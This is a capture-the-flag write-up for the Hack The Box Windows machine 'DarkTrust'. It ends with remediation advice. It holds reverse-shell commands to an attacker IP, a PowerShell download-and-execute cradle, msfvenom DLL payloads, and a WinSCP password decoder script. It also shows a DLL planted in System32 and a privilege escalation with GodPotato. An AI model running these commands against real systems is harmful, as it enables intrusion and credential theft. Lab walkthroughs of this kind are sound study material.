---
title: "DarkTrust"
platform: "HTB"
difficulty: "Medium"
os: "Windows"
date: 2026-12-13
summary: "An IIS / ASP.NET RCE (NemesIIS, CVE-2026-142748) gives a shell as svc_web, sarah's saved WinSCP session password decodes into an RDP login, and a Servicing Stack elevation bug (Trustfall, CVE-2026-88235) plants a DLL that loads as NETWORK SERVICE, whose SeImpersonatePrivilege GodPotato turns into SYSTEM."
tags: ["iis","cve-2026-142748","winscp","rdp","cve-2026-88235","seimpersonate","godpotato"]
order: 5
---

## User Flag
- Recon:
    - ![image](./img-01.png)
      <span class="caption">Only 443 (IIS, cert for DarkTrust) and 3389 (RDP) answer, and rdp-ntlm-info gives away the Windows build, 10.0.26100.</span>
- We can see a web page and a rdp port open, which might indicate we need to get the creds from the web and then rdp in
- Visiting shows timeout, hmm
- Let's literally just try the recently NemesIIS CVE, because its recently released, and is windows, and there's a large IIS on the badge
    - ![image](./img-02.png)
- Cloning and running: `python3 orpheus_iis.py -url https://10.129.79.0 --insecure --engine cmd --cmd "bash -c 'bash -i > /dev/tcp/10.10.14.5/4444 0>&1 2>&1'"
`
- Oh waiiiiit i forgot this is a Windows machine, then getting a revshell is a bit more tiring now, let's try this:
    - `sudo apt install nishang`
    - `cp /usr/share/nishang/Shells/Invoke-PowerShellTcp.ps1 rev.ps1`
    - `echo 'Invoke-PowerShellTcp -Reverse -IPAddress 10.10.16.159 -Port 443' >> rev.ps1`
    - `python3 -m http.server 80` on a terminal with the `rev.ps1`
    - `rlwrap nc -lvnp 443` (always use rlwrap!!!) listener
    - Then build this payload: (or else it might break if we do it all inline)
        - `CMD="IEX(New-Object Net.WebClient).DownloadString('http://10.10.16.159/rev.ps1')"`
        - `B64=$(echo -n "$CMD" | iconv -t UTF-16LE | base64 -w0)`
    - Lastly, send it thru our PoC `python3 orpheus_iis.py -url https://10.129.79.0 --insecure --engine cmd --cmd "powershell -nop -w hidden -enc $B64"`
        - ![image](./img-03.png)
- After we're in, usually in a web server we always want to hunt for credentials in configs
    - So we do `dir C:\inetpub\ -Recurse -Include web.config,*.config -ErrorAction SilentlyContinue`
        - ![image](./img-04.png)
        - But the configs do not seem useful
            - ![image](./img-05.png)
- Wait but after some enumeration (`Get-ChildItem C:\Users\svc_web -Recurse -Force -ErrorAction SilentlyContinue | Select FullName`) i found out that i'm already the user? I don't need to do lateral mvmt??? Great!
    - ![image](./img-06.png)

## Root Flag
- Let's just run a script to check for privesc ways:
    - first grab that `wget https://github.com/itm4n/PrivescCheck/releases/latest/download/PrivescCheck.ps1`, Then server using http again
    - `IEX(New-Object Net.WebClient).DownloadString('http://10.10.16.159/PrivescCheck.ps1'); Invoke-PrivescCheck` on target
    - But it doesn't work, not sure why

- Let's focus on this first, there is a user called Sarah in C:/Users, and from `net user sarah`
    - ![image](./img-07.png)
- We see that she is Remote Desktop Users... coincedentally rdp is open, so maybe this is the way in?
- `cmdkey /list` nothing
- `Get-ChildItem C:\ -Recurse -Include *.txt,*.ps1,*.bat,*.xml,*.config,*.ini,*.rdp,*.kdbx -ErrorAction SilentlyContinue | Select-String -Pattern "sarah" -List | Select Path` Let's see if we can read anything that mentions sarah
    - ![image](./img-08.png)
- Ok, lets see:
    - ![image](./img-09.png)
      <span class="caption">sarah's saved WinSCP session for dc.darktrust.htb: the password is only obfuscated hex, not real encryption.</span>
- Interesing, let's write a winscp decode script
```python
#!/usr/bin/env python3
import sys

MAGIC = 0xA3
FLAG = 0xFF


def decrypt(host: str, user: str, hexpass: str) -> str:
    nibbles = [int(c, 16) for c in hexpass.strip()]

    def next_byte() -> int:
        a, b = nibbles.pop(0), nibbles.pop(0)
        return (~(((a << 4) + b) ^ MAGIC)) & 0xFF

    flag = next_byte()
    if flag == FLAG:
        next_byte()                 # reserved byte
        length = next_byte()
    else:
        length = flag

    skip = next_byte() * 2          # random padding, in nibbles
    del nibbles[:skip]

    result = "".join(chr(next_byte()) for _ in range(length))

    if flag == FLAG:
        key = user + host
        if result.startswith(key):
            result = result[len(key):]
    return result


if __name__ == "__main__":
    if len(sys.argv) != 4:
        sys.exit(__doc__)
    print(decrypt(sys.argv[1], sys.argv[2], sys.argv[3]))
```
    
- ![image](./img-10.png)
  <span class="caption">Feeding host, user and hex to the decode script gives sarah's plaintext password.</span>
- Rdp now:
    - `xfreerdp /v:10.129.79.0 /u:sarah /p:'eHZGymcLkQnN7!' `
    - ![image](./img-11.png)
      <span class="caption">RDP as sarah drops into SConfig on Windows Server 2025 Core, not a desktop (option 15 gets you a PowerShell prompt).</span>
- Interesing i'm in a datacenter console, how do i even privesc lol
    - However, due to this box being so CVE-heavy, I found another one useful called Trustfall
        - ![image](./img-12.png)
- Let's grab the poc.c files and compile them
- `x86_64-w64-mingw32-gcc poc.c -o poc.exe -municode -lole32 -loleaut32 -luuid
`
- Lastly, we still need our malicious dll file:
    - `msfvenom -p windows/x64/exec CMD='net localgroup administrators sarah /add' -f dll -o payload.dll` let's use this to add sarah to admins -> this fails
    - So let's try to let SYSTEM connect back to us, this way we would have a rootshell right: `msfvenom -p windows/x64/shell_reverse_tcp LHOST=10.10.16.159 LPORT=9001 -f dll -o tzres.dll`
- Serve and grab from box:
    - `python3 -m http.server 80`
    - then on the server:
        - `iwr http://10.10.16.159/poc.exe -OutFile poc.exe`
        - `iwr http://10.10.16.159/tzres.dll -OutFile tzres.dll`
        - Then we do the dll injection:
            - `./poc.exe copy --src tzres.dll --dst C:\Windows\System32\wben\tzres.dll`
            - Set up listener
            - Trigger it: `systeminfo | Out-Null`
- ![image](./img-13.png)
- See that we have this many privileges!
    - Wait, look at `whoami` though: it's `nt authority\network service`, not SYSTEM. The DLL gets loaded by a Windows service running as NETWORK SERVICE, so it was never a root shell. That's also why the "add sarah to administrators" DLL failed: NETWORK SERVICE can't touch the admins group either.
    - Lesson: always `whoami` the second a callback lands, don't assume it's SYSTEM
- Because we have `SeImpersonatePrivilege`, so godpotato is in play.
    - on kali first get `wget https://github.com/BeichenDream/GodPotato/releases/latest/download/GodPotato-NET4.exe`
    - Go to `C:\Users\Public`
    - `curl.exe -o gp.exe http://10.10.16.159/GodPotato-NET4.exe`
    - `.\gp.exe -cmd "cmd /c type C:\Users\Administrator\Desktop\root.txt"`

 ![image](./img-14.png)

## Remediation

- **Patch IIS / ASP.NET.** The foothold was NemesIIS ([CVE-2026-142748](https://nvd.nist.gov/vuln/detail/CVE-2026-142748)), unauthenticated command execution in classic ASP.NET 4.x on IIS 10, with a public PoC two days after release. Install Microsoft's fix, and SConfig on the box literally showed `Update setting: Manual`, so turn on automatic updates (or a real patch cycle) for internet-facing servers.
- **Run the site as a throwaway identity.** Commands ran as `svc_web`, a named local user with a profile and read access to `C:\Program Files`. Use the default `ApplicationPoolIdentity` (a virtual account) so a web RCE lands in an account that owns nothing else.
- **Don't let WinSCP keep passwords in a shared file.** `C:\Program Files\WinSCP\WinSCP.ini` held sarah's saved session, and any user could read it. WinSCP only *obfuscates* saved passwords (it's reversible with a short script), so set a master password or don't save passwords at all. Keep the config in the user's own profile, and rotate sarah's password.
- **Shrink RDP.** sarah was in **Remote Desktop Users** and 3389 was open to everyone (`Remote desktop: Enabled (all clients)`). Limit RDP to an admin network or VPN, keep NLA on, and only give the right to people who need it.
- **Patch the Servicing Stack.** Trustfall ([CVE-2026-88235](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-88235)) let a standard user copy a file into `C:\Windows\System32`, so a DLL dropped there got loaded by a Windows component. Install the update, and alert on new or changed DLLs in System32 that weren't written by TrustedInstaller.
- **Treat service accounts as one step from SYSTEM.** The planted DLL ran as `NETWORK SERVICE`, which has `SeImpersonatePrivilege` by design, and GodPotato turned that into SYSTEM. You can't strip the privilege from built-in service accounts, so the fix is the patches above. On top of that, watch for potato tools and for service processes spawning `cmd` / `powershell` (EDR or Sysmon process-creation rules).

### References

- [CVE-2026-142748 – NemesIIS (NVD)](https://nvd.nist.gov/vuln/detail/CVE-2026-142748)
- [CVE-2026-88235 – Servicing Stack Updates elevation of privilege (MSRC)](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2026-88235)
- [WinSCP – Security of stored credentials](https://winscp.net/eng/docs/security_credentials)
- [Microsoft – Application pool identities](https://learn.microsoft.com/en-us/iis/manage/configuring-security/application-pool-identities)
